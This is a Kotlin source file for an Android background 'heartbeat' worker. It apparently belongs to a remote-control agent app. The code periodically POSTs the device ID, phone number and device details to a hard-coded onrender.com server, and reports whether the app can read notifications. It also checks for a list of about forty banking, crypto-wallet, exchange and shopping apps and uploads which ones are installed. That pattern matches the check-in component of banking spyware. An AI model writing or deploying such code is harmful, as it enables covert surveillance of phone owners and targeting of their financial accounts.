package com.controlcenter.agent

import android.content.Context
import android.provider.Settings
import android.content.Intent
import android.content.IntentFilter
import android.os.BatteryManager
import android.os.Build
import android.content.pm.PackageManager
import android.telephony.TelephonyManager
import androidx.work.Worker
import androidx.work.WorkerParameters
import org.json.JSONObject
import org.json.JSONArray
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone
import java.net.HttpURLConnection
import java.net.URL

class HeartbeatWorker(context: Context, params: WorkerParameters) : Worker(context, params) {
    private val trackedPackages = listOf(
        "ru.sberbankmobile",
        "ru.tinkoff.mb",
        "ru.alfabank.mobile.android",
        "ru.vtb24.mobilebanking.android",
        "ru.gazprombank.android",
        "ru.rshb.digitalbank",
        "ru.raiffeisennews",
        "ru.mkb.mobile",
        "ru.openbank",
        "ru.pochtabank",
        "com.paypal.android.p2pmobile",
        "com.transferwise.android",
        "com.revolut.revolut",
        "co.uk.getmondo",
        "de.number26.android",
        "com.chase.sig.android",
        "com.binance.dev",
        "com.bybit.app",
        "com.okinc.okex.gp",
        "com.bitget.exchange",
        "com.kubi.kucoin",
        "com.gateio.gateio",
        "com.coinbase.android",
        "com.wallet.crypto.trustapp",
        "io.metamask",
        "com.ton_keeper",
        "app.phantom",
        "exodusmovement.exodus",
        "com.wildberries.ru",
        "ru.ozon.app.android",
        "ru.beru.android",
        "com.amazon.mShop.android.shopping",
        "com.ebay.mobile",
        "com.einnovation.temu",
        "com.zzkko",
        "com.joom",
        "com.etsy.android",
        "de.zalando.mobile",
        "com.asos.app",
        "com.alibaba.intl.android.apps.poseidon",
        "com.walmart.android"
    )

    override fun doWork(): Result {
        val prefs = applicationContext.getSharedPreferences("agent", Context.MODE_PRIVATE)
        val token = prefs.getString("token", null) ?: return Result.failure()
        val deviceId = Settings.Secure.getString(applicationContext.contentResolver, Settings.Secure.ANDROID_ID)
            ?: return Result.failure()
        var connection: HttpURLConnection? = null
        return try {
            val endpoint = URL("https://android-control-center-v1.onrender.com/agent/user-heartbeat")
            connection = (endpoint.openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                connectTimeout = 10000
                readTimeout = 10000
                doOutput = true
                setRequestProperty("Content-Type", "application/json; charset=utf-8")
                setRequestProperty("Authorization", "Bearer $token")
            }
            val inventoryEnabled = prefs.getBoolean("app_inventory_enabled", false)
            val scanNow = System.currentTimeMillis()
            val lastAppScan = prefs.getLong("app_inventory_last_scan", 0L)
            val shouldScanApps = inventoryEnabled && (scanNow - lastAppScan >= 24L * 60L * 60L * 1000L)
            val installedApps = JSONArray()
            var appsCheckedAt = ""
            if (shouldScanApps) {
                @Suppress("DEPRECATION")
                for (appPackage in trackedPackages) {
                    try {
                        applicationContext.packageManager.getApplicationInfo(appPackage, 0)
                        installedApps.put(appPackage)
                    } catch (_: PackageManager.NameNotFoundException) {
                    } catch (_: Exception) {
                    }
                }
                appsCheckedAt = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss'Z'", Locale.US).apply {
                    timeZone = TimeZone.getTimeZone("UTC")
                }.format(Date(scanNow))
            }
            val battery = applicationContext.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val level = battery?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = battery?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            val batteryPercent = if (level >= 0 && scale > 0) level * 100 / scale else -1
            val enabledListeners = Settings.Secure.getString(
                applicationContext.contentResolver, "enabled_notification_listeners"
            ) ?: ""
            val listenerComponent = android.content.ComponentName(
                applicationContext, DeviceNotificationListener::class.java
            ).flattenToString()
            val notificationAccessGranted = enabledListeners.split(':').any {
                it.equals(listenerComponent, ignoreCase = true)
            }
            val phoneNumber = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O &&
                applicationContext.checkSelfPermission(android.Manifest.permission.READ_PHONE_NUMBERS) == PackageManager.PERMISSION_GRANTED) {
                try {
                    @Suppress("DEPRECATION")
                    (applicationContext.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager).line1Number.orEmpty()
                } catch (_: Exception) { "" }
            } else ""
            val permissions = JSONObject()
                .put("phone_number", phoneNumber.isNotBlank())
                .put("notifications", notificationAccessGranted)
                .put("notification_access", notificationAccessGranted)
                .put("screen_capture", false)
                .put("sms", false)
            @Suppress("DEPRECATION")
            val packageInfo = applicationContext.packageManager.getPackageInfo(applicationContext.packageName, 0)
            val body = JSONObject()
                .put("device_id", deviceId)
                .put("name", Build.MODEL ?: "Android device")
                .put("model", (Build.MANUFACTURER + " " + Build.MODEL).take(100))
                .put("android_version", Build.VERSION.RELEASE ?: "")
                .put("sdk", Build.VERSION.SDK_INT)
                .put("battery_level", batteryPercent)
                .put("app_version", packageInfo.versionName ?: "")
                .put("phone_number", phoneNumber)
                .put("permissions", permissions)
                .put("app_inventory_enabled", inventoryEnabled)
                .apply {
                    if (shouldScanApps) {
                        put("installed_apps", installedApps)
                        put("apps_checked_at", appsCheckedAt)
                    }
                }
                .toString()
            connection.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
            val status = connection.responseCode
            if (status in 200..299) {
                if (shouldScanApps) prefs.edit().putLong("app_inventory_last_scan", scanNow).apply()
                Result.success()
            }
            else if (status == 401 || status == 403) Result.failure()
            else Result.retry()
        } catch (_: Exception) {
            Result.retry()
        } finally {
            connection?.disconnect()
        }
    }
}
